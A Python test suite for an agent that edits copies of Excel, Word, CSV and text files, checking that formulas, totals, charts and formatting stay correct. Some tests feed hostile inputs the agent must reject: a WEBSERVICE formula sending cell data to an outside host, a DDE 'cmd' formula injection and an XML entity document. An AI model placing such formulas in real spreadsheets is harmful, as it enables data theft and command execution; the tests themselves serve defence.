"""ChangeFile: only what was asked for changes, the first file never, and what counts goes on counting.
    python3 tests/change_file_test.py
"""
import io, json, os, re, sys, tempfile, types, zipfile
import xml.etree.ElementTree as ET
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "agents"))
_b = types.ModuleType("basic_agent"); _b.BasicAgent = type("BasicAgent", (), {"__init__": lambda s, name=None, metadata=None: None}); sys.modules["basic_agent"] = _b
root = os.path.realpath(tempfile.mkdtemp()); os.environ["OPENRAPPTER_HOME"] = root
at = os.path.join(root, "mind", "homes", "me"); os.makedirs(at); os.chdir(at)
import change_file_agent as C, make_file_agent as M, read_file_agent as R
lies = os.path.join(root, "given", "filled"); mine = os.path.join(root, "Mine"); os.makedirs(mine)
R.home = lambda: at

def hand(name, data):
    p = os.path.join(mine, name); open(p, "wb").write(data)
    g = os.path.join(root, "mind", "given.json"); all_ = json.load(open(g)) if os.path.exists(g) else []
    json.dump(all_ + [{"path": p, "to": "me", "at": 1}], open(g, "w")); return p

def change(file, *changes):
    had = {n: open(os.path.join(mine, n), "rb").read() for n in os.listdir(mine)}; made = set(os.listdir(lies)) if os.path.isdir(lies) else set()
    r = json.loads(C.ChangeFileAgent().perform(file=file, changes=list(changes)))
    assert had == {n: open(os.path.join(mine, n), "rb").read() for n in os.listdir(mine)}, "their own file was written to"
    if r["status"] == "error":
        assert (set(os.listdir(lies)) if os.path.isdir(lies) else set()) == made, "half a copy was left"
        return r, None
    z = zipfile.ZipFile(os.path.join(lies, r["made"])) if r["made"].endswith("x") else None
    if z:
        assert z.testzip() is None
        for n in z.namelist():
            if n.endswith((".xml", ".rels")): ET.fromstring(z.read(n))
    return r, z

def seen(z):
    """{B3: (what it shows, its formula)} of the first sheet, read by another reader than the one that wrote it."""
    ns = "{http://schemas.openxmlformats.org/spreadsheetml/2006/main}"
    shared = ["".join(t.text or "" for t in s.iter(ns + "t")) for s in ET.fromstring(z.read("xl/sharedStrings.xml"))] if "xl/sharedStrings.xml" in z.namelist() else []
    out = {}; last = (0, 0)
    for row in ET.fromstring(z.read("xl/worksheets/sheet1.xml")).iter(ns + "row"):
        for c in row:
            x, y = re.fullmatch(r"([A-Z]+)(\d+)", c.get("r")).groups(); here = (int(y), C.count(x)); assert here > last and y == row.get("r"), "out of order"; last = here
            v = c.find(ns + "v"); v = None if v is None else v.text; f = c.find(ns + "f")
            v = shared[int(v)] if c.get("t") == "s" else "".join(t.text or "" for t in c.iter(ns + "t")) if c.get("t") == "inlineStr" else v
            out[c.get("r")] = (v, None if f is None else f.text, c.get("s"))
    return out

# A table as Excel writes one: shared words, a shared formula, a day, a chart, a rule, a note, a picture's place, a name, a second sheet.
S = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"
rels = lambda *l: '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">%s</Relationships>' % "".join('<Relationship Id="rId%d" Type="%s%s" Target="%s"/>' % (i + 1, REL, k, t) for i, (k, t) in enumerate(l))
words = ["Month", "Rent", "Power", "Sum", "August", "September", "Total", "Paid on", "Share", "Teh bill"]
s = lambda r, i, l="0": '<c r="%s" s="%s" t="s"><v>%d</v></c>' % (r, l, i)
n = lambda r, v, l="2": '<c r="%s" s="%s"><v>%s</v></c>' % (r, l, v)
sheet = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet %s xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" mc:Ignorable="x14ac xr" xmlns:x14ac="http://schemas.microsoft.com/office/spreadsheetml/2009/9/ac" xmlns:xr="http://schemas.microsoft.com/office/spreadsheetml/2014/revision">' % S
  + '<dimension ref="A1:E4"/><sheetViews><sheetView workbookViewId="0"><pane ySplit="1" topLeftCell="A2"/><selection activeCell="B4" sqref="B4"/></sheetView></sheetViews><cols><col min="1" max="1" width="20"/><col min="2" max="4" width="12"/><col min="5" max="5" width="30"/></cols><sheetData>'
  + '<row r="1" spans="1:5">' + s("A1", 0, "1") + s("B1", 1, "1") + s("C1", 2, "1") + s("D1", 3, "1") + s("E1", 7, "1") + "</row>"
  + '<row r="2" spans="1:5">' + s("A2", 4) + n("B2", 1400) + n("C2", 80) + '<c r="D2" s="2"><f t="shared" ref="D2:D3" si="0">SUM(B2:C2)</f><v>1480</v></c>' + n("E2", 46235, "3") + "</row>"
  + '<row r="3" spans="1:5" ht="22" customHeight="1">' + s("A3", 5) + n("B3", 1400) + n("C3", 95.5) + '<c r="D3" s="2"><f t="shared" si="0"/><v>1495.5</v></c>' + n("E3", 46266, "3") + "</row>"
  + '<row r="4" spans="1:5">' + s("A4", 6, "1") + '<c r="B4" s="2"><f>SUM(B2:B3)</f><v>2800</v></c><c r="C4" s="2"><f>SUM(C2:C3)</f><v>175.5</v></c><c r="D4" s="2"><f>SUM(D2:D3)</f><v>2975.5</v></c></row>'
  + '</sheetData><mergeCells count="1"><mergeCell ref="A6:C6"/></mergeCells><conditionalFormatting sqref="C2:C3"><cfRule type="expression" priority="1"><formula>C2&gt;90</formula></cfRule></conditionalFormatting><drawing r:id="rId1"/><legacyDrawing r:id="rId3"/></worksheet>')
second = '<worksheet %s><sheetData><row r="1">%s<c r="B1"><f>Costs!D4/2</f><v>1487.75</v></c><c r="C1"><f>VLOOKUP("August",Costs!A2:D3,4)</f><v>1480</v></c><c r="D1"><f>LEN("A2")</f><v>2</v></c></row></sheetData></worksheet>' % (S, s("A1", 8, "0"))
styles = '<styleSheet %s><numFmts count="1"><numFmt numFmtId="164" formatCode="&quot;$&quot;#,##0.00"/></numFmts><cellXfs count="4"><xf numFmtId="0"/><xf numFmtId="0"/><xf numFmtId="164"/><xf numFmtId="14"/></cellXfs></styleSheet>' % S
parts = {
  "[Content_Types].xml": '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/calcChain.xml" ContentType="c"/></Types>',
  "_rels/.rels": rels(("officeDocument", "xl/workbook.xml")),
  "xl/workbook.xml": '<workbook %s><sheets><sheet name="Costs" sheetId="1" r:id="rId1"/><sheet name="My share" sheetId="2" r:id="rId2"/></sheets><definedNames><definedName name="power">Costs!$C$2:$C$3</definedName></definedNames><calcPr calcId="1"/></workbook>' % S,
  "xl/_rels/workbook.xml.rels": rels(("worksheet", "worksheets/sheet1.xml"), ("worksheet", "worksheets/sheet2.xml"), ("sharedStrings", "sharedStrings.xml"), ("styles", "styles.xml"), ("calcChain", "calcChain.xml")),
  "xl/worksheets/sheet1.xml": sheet, "xl/worksheets/sheet2.xml": second, "xl/styles.xml": styles, "xl/calcChain.xml": "<calcChain %s/>" % S,
  "xl/sharedStrings.xml": "<sst %s>%s</sst>" % (S, "".join("<si><t>%s</t></si>" % w for w in words)),
  "xl/worksheets/_rels/sheet1.xml.rels": rels(("drawing", "../drawings/drawing1.xml"), ("comments", "../comments1.xml"), ("vmlDrawing", "../drawings/vmlDrawing1.vml")),
  "xl/drawings/drawing1.xml": '<xdr:wsDr xmlns:xdr="d"><xdr:twoCellAnchor><xdr:from><xdr:col>1</xdr:col><xdr:row>6</xdr:row></xdr:from><xdr:to><xdr:col>4</xdr:col><xdr:row>12</xdr:row></xdr:to></xdr:twoCellAnchor></xdr:wsDr>',
  "xl/comments1.xml": '<comments %s><commentList><comment ref="A4"/></commentList></comments>' % S,
  "xl/drawings/vmlDrawing1.vml": "<xml><br><x:Row>3</x:Row><x:Column>0</x:Column></xml>",
  "xl/charts/chart1.xml": '<c:chart xmlns:c="c"><c:f>Costs!$B$2:$B$3</c:f><c:f>\'My share\'!$B$1</c:f></c:chart>',
  "xl/media/image1.png": "\x89PNG\x00\x01",
}
def pack(parts):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for k, v in parts.items(): z.writestr(k, v.encode("latin-1") if k.endswith(".png") else v)
    return b.getvalue()
hand("Budget.xlsx", pack(parts))

# A cash book: what is left at the end is the new last line's, whatever is added; and letters that a formula gives are counted anew.
def f(at, w, v="0", more=""): return '<c r="%s"%s><f>%s</f><v>%s</v></c>' % (at, more, w, v)
def n(at, v): return '<c r="%s"><v>%s</v></c>' % (at, v)
book = '<worksheet %s><sheetData><row r="1">%s</row><row r="2">%s</row><row r="3">%s</row><row r="4">%s</row><row r="5">%s</row></sheetData></worksheet>' % (S, s("A1", 0) + s("B1", 1) + s("C1", 2),
  n("A2", 10) + f("C2", "A2-B2", "10"), n("B3", 4) + f("C3", "C2+A3-B3", "6"), f("A4", "SUM(A2:A3)", "10") + f("B4", "SUM(B2:B3)", "4") + f("C4", "$C$3", "6"), f("C5", 'IF(C4&gt;15,"good","low")', "low", ' t="str"') + f("D5", "C4/A9", "#DIV/0!", ' t="e"'))
hand("Cash.xlsx", pack(dict(parts, **{"xl/worksheets/sheet1.xml": book})))
r, z = change("Cash.xlsx", {"after": "3", "add": [12, None, None], "sheet": "Costs"}, {"after": "3", "add": [None, 1, None], "sheet": "Costs"}); g = seen(z)
assert g["C4"][:2] == ("18.0", "C3+A4-B4") and g["C5"][:2] == ("17.0", "C4+A5-B5") and g["C6"][:2] == ("17.0", "$C$5") and g["A6"][:2] == ("22.0", "SUM(A2:A5)") and g["C7"][0] == "good" and g["D7"][0] == "#DIV/0!" and r["counts now"]["Costs!C6"] == 17 and r["counts now"]["Costs!C7"] == "good", (g, r)

again = seen(change("Cash.xlsx", {"after": "3", "add": [12, None, None], "sheet": "Costs"}, {"after": "4", "add": [None, 1, None], "sheet": "Costs"})[1]); assert again == g, again

# Read first, as it stands there: days as days, sums with what they count.
read = json.loads(R.ReadFileAgent().perform(file="Budget.xlsx"))["text"]
assert read.startswith("[sheet Costs]\nA1: Month  |") and "D2: 1480 (=SUM(B2:C2))  |  E2: 2026-08-01" in read and "D3: 1495.5 (= as in D2)" in read and "[sheet My share]" in read, read
# "Add October": a row before the total. Everything that ends there takes it in.
r, z = change("Budget.xlsx", {"after": "3", "add": ["October", 1450, "$120.50", None, "2026-10-01"], "sheet": "Costs"})
assert r["status"] == "success" and r["made"] == "Budget changed.xlsx", r
g = seen(z)
assert [g[k][0] for k in ("A4", "B4", "C4")] == ["October", "1450", "120.5"] and g["D4"] == ("1570.5", "SUM(B4:C4)", "2") and g["E4"][0] == "46296" and g["E4"][2] == "3", g
assert g["D3"][1] == "SUM(B3:C3)" and g["A5"][0] == "Total" and g["B5"] == ("4250.0", "SUM(B2:B4)", "2") and g["C5"][:2] == ("296.0", "SUM(C2:C4)") and g["D5"][:2] == ("4546.0", "SUM(D2:D4)"), g
x = lambda n: z.read(n).decode()
one, two = x("xl/worksheets/sheet1.xml"), x("xl/worksheets/sheet2.xml")
assert 'mc:Ignorable="x14ac xr"' in one and "xmlns:xr=" in one and 'sqref="C2:C4"' in one and 'ref="A7:C7"' in one and 'ht="22"' in one.split('r="4"')[1].split(">")[0], one
assert "Costs!D5/2" in two and "Costs!A2:D4" in two and '"A2"' in two.replace("&quot;", '"') and "<v>2273.0</v>" in two and "<v>1480</v>" not in two and "<v>2</v>" in two, two
assert r["not counted"]["cells"] == ["My share!C1"] and r["counts now"]["My share!B1"] == 2273, r
assert "Costs!$B$2:$B$4" in x("xl/charts/chart1.xml") and "'My share'!$B$1" in x("xl/charts/chart1.xml") and "Costs!$C$2:$C$4" in x("xl/workbook.xml") and 'fullCalcOnLoad="1"' in x("xl/workbook.xml")
assert 'ref="A5"' in x("xl/comments1.xml") and "<x:Row>4</x:Row>" in x("xl/drawings/vmlDrawing1.vml") and "<xdr:row>7</xdr:row>" in x("xl/drawings/drawing1.xml") and "<xdr:row>13</xdr:row>" in x("xl/drawings/drawing1.xml")
assert "xl/calcChain.xml" not in z.namelist() and "calcChain" not in x("[Content_Types].xml") + x("xl/_rels/workbook.xml.rels") and z.read("xl/media/image1.png") == b"\x89PNG\x00\x01"
assert r["counts now"]["Costs!D5"] == 4546 and "Costs!B5" in r["counts now"], r

# A column in between, a cell, and a word, all named as they were read. Two rows after one another stay in their order.
r, z = change("Budget.xlsx", {"after": "C", "add": ["Water", 30, 31, None], "sheet": "Costs"}, {"cell": "B2", "to": 1000, "sheet": "Costs"}, {"cell": "E3", "to": "2026-09-05", "sheet": "Costs"}, {"cell": "D4", "to": "=SUM(D2:D3)", "sheet": "Costs"})
g = seen(z); assert g["D1"][0] == "Water" and g["D4"][:2] == ("61.0", "SUM(D2:D3)") and g["E2"][:2] == ("1110.0", "SUM(B2:D2)") and g["E4"][1] == "SUM(E2:E3)" and g["F3"][0] == "46270" and g["B2"][0] == "1000", g
assert '<col min="6" max="6" width="30"/>' in z.read("xl/worksheets/sheet1.xml").decode() and "D2&gt;" not in z.read("xl/worksheets/sheet1.xml").decode()
r, z = change("Budget.xlsx", {"after": 3, "add": [["Oct", 1, 2], ["Nov", 3, 4]], "sheet": "costs"}, {"after": 3, "add": ["Dec", 5, 6], "sheet": "Costs"}, {"after": 1, "add": ["July", 10, 10], "sheet": "Costs"})
assert "<formula>C2&gt;90</formula>" in z.read("xl/worksheets/sheet1.xml").decode(); g = seen(z); assert [g["A%d" % i][0] for i in range(1, 9)] == ["Month", "July", "August", "September", "Oct", "Nov", "Dec", "Total"] and g["B8"][:2] == ("2819.0", "SUM(B2:B7)") and g["B2"][2] == "2" and g["D2"][:2] == ("20.0", "SUM(B2:C2)"), g
# Taking out: sums close up; what something counts with stays.
r, z = change("Budget.xlsx", {"remove": "2", "sheet": "Costs"}); g = seen(z); assert '<conditionalFormatting sqref="C2:C2">' in z.read("xl/worksheets/sheet1.xml").decode() and "<formula>C2&gt;90</formula>" in z.read("xl/worksheets/sheet1.xml").decode(); assert g["B3"][:2] == ("1400.0", "SUM(B2:B2)") and g["D2"][1] == "SUM(B2:C2)" and g["A2"][0] == "September", g
r, _ = change("Budget.xlsx", {"remove": "4", "sheet": "Costs"}); assert r["status"] == "error" and "counts with" in r["message"], r
# Sheets that count with each other, there and back; a circle has no number.
two_ = {k: v for k, v in parts.items() if k in ("[Content_Types].xml", "_rels/.rels", "xl/workbook.xml", "xl/_rels/workbook.xml.rels", "xl/styles.xml", "xl/sharedStrings.xml", "xl/calcChain.xml")}
f = lambda r, x: '<c r="%s"><f>%s</f><v>7</v></c>' % (r, x)
ws = lambda *rows: "<worksheet %s><sheetData>%s</sheetData></worksheet>" % (S, "".join('<row r="%d">%s</row>' % (i + 1, "".join(r)) for i, r in enumerate(rows)))
two_["xl/worksheets/sheet1.xml"] = ws((n("A1", 1), f("B1", "'My share'!A2+1")), (n("A2", 2), f("B2", "B1*2")), (f("A3", "SUM(A1:A2)"), f("B3", "'My share'!B1")))
two_["xl/worksheets/sheet2.xml"] = ws((f("A1", "SUM(Costs!A1:A2)"), f("B1", "Costs!B3")), (f("A2", "A1-20"), f("B2", "Costs!Z9")))
hand("Two.xlsx", pack(two_)); r, z = change("Two.xlsx", {"cell": "A1", "to": 5, "sheet": "Costs"}); g = seen(z)
assert (g["A3"][0], g["B1"][0], g["B2"][0]) == ("7.0", "-12.0", "-24.0") and "not counted" not in r, (g, r)
r, z = change("Two.xlsx", {"cell": "B1", "to": "='My share'!B1", "sheet": "Costs"}, {"cell": "B3", "to": "=B1", "sheet": "Costs"}); assert set(r["not counted"]["cells"]) == {"Costs!B1", "Costs!B2", "Costs!B3", "My share!B1"} and "counts now" not in r, r
# A balance that runs down the page takes the new line along.
three = dict(two_); three["xl/worksheets/sheet1.xml"] = ws((s("A1", 0), s("B1", 1)), (n("A2", 10), f("B2", "A2")), (n("A3", 20), f("B3", "B2+A3")), (n("A4", 30), f("B4", "B3+A4")), (n("A5", 40), f("B5", "B4+A5")), (f("A6", "SUM(A2:A5)"),)); three["xl/worksheets/sheet2.xml"] = ws()
hand("Balance.xlsx", pack(three)); r, z = change("Balance.xlsx", {"after": 3, "add": [5, None], "sheet": "Costs"}); g = seen(z)
assert g["B3"] == ("7", "B2+A3", None) and [g["B%d" % i][1] for i in range(4, 7)] == ["B3+A4", "B4+A5", "B5+A6"] and g["A7"][0] == "105.0", g
r, z = change("Balance.xlsx", {"after": 5, "add": [[1], [2]], "sheet": "Costs"}); g = seen(z); assert [g["B%d" % i][1] for i in (6, 7)] == ["B5+A6", "B6+A7"] and g["A8"][:2] == ("103.0", "SUM(A2:A7)"), g
# Sorted: whole rows, each with its own sum; the total below stays. Blank ones go last.
made = json.loads(M.MakeFileAgent().perform(kind="excel", name="Sort", rows=[["Who", "A", "B", "Sum", "Day"], ["pear", 3, 1, "=B2+C2", "2026-03-01"], ["Apple", 1, 1, "=SUM(B3:C3)", "2026-01-01"], [None, 9, 9, "=B4+C4", None], ["fig", 2, 5, "=B5+C5", "2026-02-01"], ["Total", "=SUM(B2:B5)", None, "=SUM(D2:D5)", None]]))["made"]
r, z = change(made, {"sort": "A", "rows": "2:5"}); g = seen(z)
assert [g.get("A%d" % i, ("", ""))[0] for i in range(2, 7)] == ["Apple", "fig", "pear", "", "Total"] and [g["D%d" % i][:2] for i in range(2, 7)] == [("2.0", "SUM(B2:C2)"), ("7.0", "B3+C3"), ("4.0", "B4+C4"), ("18.0", "B5+C5"), ("31.0", "SUM(D2:D5)")], (g, r)
r, z = change(made, {"after": 5, "add": ["Kiwi", 7, 7, None, "2026-04-01"]}, {"sort": "E", "rows": "2:5", "down": True}); g = seen(z); assert [g.get("A%d" % i, ("",))[0] for i in range(2, 8)] == ["pear", "fig", "Apple", "", "Kiwi", "Total"], g
for bad in ({"sort": "A"}, {"sort": "2", "rows": "2:5"}): assert change(made, bad)[0]["status"] == "error"
assert "balance" in change("Balance.xlsx", {"sort": "A", "rows": "2:5", "sheet": "Costs"})[0]["message"] and "notes" in change("Budget.xlsx", {"sort": "A", "rows": "2:4", "sheet": "Costs"})[0]["message"]
# Words in a table, spelled right.
r, z = change("Budget.xlsx", {"find": "Teh bill", "replace": "The bill"}, {"find": "Septemb", "replace": "Sept"}); assert "<t>The bill</t>" in z.read("xl/sharedStrings.xml").decode() and seen(z)["A3"][0] == "Septer", r
for bad in ({"cell": "B2", "to": '=WEBSERVICE("http://x.example/"&A1)', "sheet": "Costs"}, {"cell": "B2", "to": "=cmd|' /c calc'!A1", "sheet": "Costs"}, {"cell": "B2", "to": 1}, {"cell": "nope", "to": 1, "sheet": "Costs"}, {"find": "Nowhere", "replace": "x"}, {"after": "last", "add": ["x"], "sheet": "Costs"}, {}):
    r, _ = change("Budget.xlsx", bad); assert r["status"] == "error", bad

# A Word letter: only the wrong letters change, bold stays bold.
W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:mc="m" xmlns:w14="w14" mc:Ignorable="w14"'
run = lambda t, look="": "<w:r>%s<w:t xml:space=\"preserve\">%s</w:t></w:r>" % ("<w:rPr>%s</w:rPr>" % look if look else "", t)
par = lambda inner, look="": '<w:p w14:paraId="1">%s%s</w:p>' % ("<w:pPr>%s</w:pPr>" % look if look else "", inner)
tr = lambda *c: "<w:tr>%s</w:tr>" % "".join("<w:tc><w:tcPr/>%s</w:tc>" % par(run(x, "<w:i/>")) for x in c)
doc = "<w:document %s><w:body>%s</w:body></w:document>" % (W, par(run("Heating"), '<w:pStyle w:val="Heading1"/>') + par(run("The h") + run("aeting", "<w:b/>") + run(" is broken since Monday\u2019s frost.")) + par(run("It is cold, it is late.")) + "<w:tbl>%s</w:tbl>" % (tr("What", "Cost") + tr("Plumber", "$40") + tr("Total", "$40")) + par(run("Name") + "<w:r><w:tab/></w:r>" + run("Date")) + '<w:p><w:pPr><w:sectPr><w:pgSz w:w="1"/></w:sectPr></w:pPr>' + run("Bye") + "</w:p>")
hand("Letter.docx", pack({"[Content_Types].xml": "<Types/>", "word/document.xml": doc, "word/footer1.xml": "<w:ftr %s>%s</w:ftr>" % (W, par(run("Flat 4A"))), "word/styles.xml": "<w:styles %s/>" % W, "_xmlsignatures/sig1.xml": "<a/>"}))
r, z = change("Letter.docx", {"find": "The haeting is", "replace": "The heating is"}, {"find": "Monday's frost", "replace": "Tuesday's frost"}, {"find": "Flat 4A", "replace": "Flat 4B"})
d = z.read("word/document.xml").decode(); assert "<w:t xml:space=\"preserve\">eating</w:t>" in d and "<w:b/>" in d and "Tuesday" in d and 'mc:Ignorable="w14"' in d and "4B" in z.read("word/footer1.xml").decode() and "signature" in r, d
r, z = change("Letter.docx", {"after": "Plumber", "add": ["Heater", "$120"]}, {"after": "Plumber | $40", "add": ["Pipe"]}, {"find": "Total  |  $40", "replace": "x"}); assert r["status"] == "error", r
r, z = change("Letter.docx", {"after": "Plumber", "add": ["Heater", "$120"]}, {"after": "Plumber | $40", "add": ["Pipe"]}, {"after": "Heating", "add": "24 December\n\nDear Sam,"}, {"after": "24 December", "add": "In a hurry"}, {"remove": "It is cold, it is late."})
E = lambda z: re.findall(r"<w:tr>.*?</w:tr>|<w:p\b.*?</w:p>", z.read("word/document.xml").decode()); says = [" | ".join(re.findall(r"<w:t\b[^>]*>([^<]*)", e)) for e in E(z)]
assert says[:4] == ["Heating", "24 December", "In a hurry", "Dear Sam,"] and "In a hurry</w:t></w:r></w:p><w:p/>" in z.read("word/document.xml").decode() and says[5:10] == ["What | Cost", "Plumber | $40", "Heater | $120", "Pipe", "Total | $40"] and "It is cold" not in str(says), says
e = E(z); assert "Heading1" not in e[1] and "paraId" not in e[1] and "<w:i/>" in e[7], e
r, z = change("Letter.docx", {"find": "Total  |  $40", "replace": "Total | $160"}); d = z.read("word/document.xml").decode(); assert d.count("$40<") == 1 and "$160</w:t>" in d and d.count("<w:i/>") == 6 and change("Letter.docx", {"find": "Total | $40", "replace": "x"})[0]["status"] == "error", d
r, z = change("Letter.docx", {"remove": "Bye"}); assert "sectPr" in z.read("word/document.xml").decode() and "Bye" not in z.read("word/document.xml").decode()
for bad in ({"find": "is", "replace": "x"}, {"find": "Name\tDate", "replace": "x"}, {"find": "Heating", "replace": "a\nb"}, {"after": "nowhere", "add": "x"}, {"after": "Plumber", "add": ["a", "b", "c"]}):
    assert change("Letter.docx", bad)[0]["status"] == "error", bad
r, z = change("Letter.docx", {"find": "is", "replace": "was", "everywhere": True}); assert "it was late" in z.read("word/document.xml").decode() and "(3 times)" in r["changed"][0], r

# What was made here can be changed too, and that copy again.
made = json.loads(M.MakeFileAgent().perform(kind="excel", name="Costs", rows=[["Item", "Amount"], ["Rent", "$1,450"], ["Power", "$80"], ["Total", "=SUM(B2:B3)"]]))["made"]
r, z = change(made, {"after": 3, "add": ["Water", "$30"]}); assert r["made"] == "Costs changed.xlsx" and seen(z)["B5"][:2] == ("1560.0", "SUM(B2:B4)") and r["counts now"] == {"B5": 1560}, r
r, z = change(r["made"], {"cell": "B4", "to": 40}); assert r["made"] == "Costs changed 2.xlsx" and seen(z)["B5"][0] == "1570.0", r
made = json.loads(M.MakeFileAgent().perform(kind="word", name="Note", text="# Hi\n\n1. one\n2. two"))["made"]
r, z = change(made, {"after": "two", "add": "three"}); assert z.read("word/document.xml").decode().count("<w:numId") == 3, r

# Plain text keeps its line ends and its letters.
hand("list.csv", "Name;Pay\r\nZo\xeb;10\r\n".encode("cp1252")); r, _ = change("list.csv", {"after": "Zo\xeb;10", "add": ["Lee; Sam", 5]}, {"find": "Pay", "replace": "Paid"}); assert open(os.path.join(lies, r["made"]), "rb").read() == 'Name;Paid\r\nZo\xeb;10\r\n"Lee; Sam";5\r\n'.encode("cp1252"), r
# "Update my list": the window is asked to put it in place of theirs. Not for another version, nor for a copy to send.
run, count, asked = C.subprocess.run, C.counter, []
def window(argv, **more): asked.append(json.loads(argv[2])["swap"][0]); return types.SimpleNamespace(returncode=0, stdout=b'{"asked": 2, "moves": []}')
C.subprocess.run, C.counter = window, lambda: types.SimpleNamespace(program=lambda: "me")
hand("todo.txt", b"a\nb\n"); r, _ = change("todo.txt", {"find": "b", "replace": "c"}); assert asked == [{"made": r["made"], "file": os.path.join(mine, "todo.txt")}] and "Put back" in r["note"] and r["window"]["asked"] == 2, r
r = json.loads(C.ChangeFileAgent().perform(file="todo.txt", changes=[{"find": "b", "replace": "c"}], in_place=False)); assert len(asked) == 1 and "stands under your answer" in r["note"], r
r, _ = change("todo.txt", {"black_out": ["a"]}); assert len(asked) == 1 and "window" not in r, r
C.subprocess.run = lambda *a, **k: types.SimpleNamespace(returncode=0, stdout=b'{"asked": 2, "done": true, "note": "It is in place already."}'); r, _ = change("todo.txt", {"find": "b", "replace": "c"}); assert r["note"] == "It is in place already.", r
C.subprocess.run = lambda *a, **k: types.SimpleNamespace(returncode=1, stdout=b'{"error": "no"}'); r, _ = change("todo.txt", {"find": "b", "replace": "c"}); assert "window" not in r and "stands under" in r["note"], r
C.subprocess.run, C.counter = run, count
# Nothing that was not handed over, and nothing it cannot open.
open(os.path.join(mine, "secret.txt"), "w").write("x"); assert change("secret.txt", {"find": "x", "replace": "y"})[0]["status"] == "error"
hand("locked.xlsx", b"\xd0\xcf\x11\xe0 locked"); assert "password" in change("locked.xlsx", {"cell": "A1", "to": 1})[0]["message"]
hand("bomb.docx", pack({"word/document.xml": '<!DOCTYPE x [<!ENTITY a "b">]><x/>'})); assert change("bomb.docx", {"find": "a", "replace": "b"})[0]["status"] == "error"
print("files are changed as copies, all right")
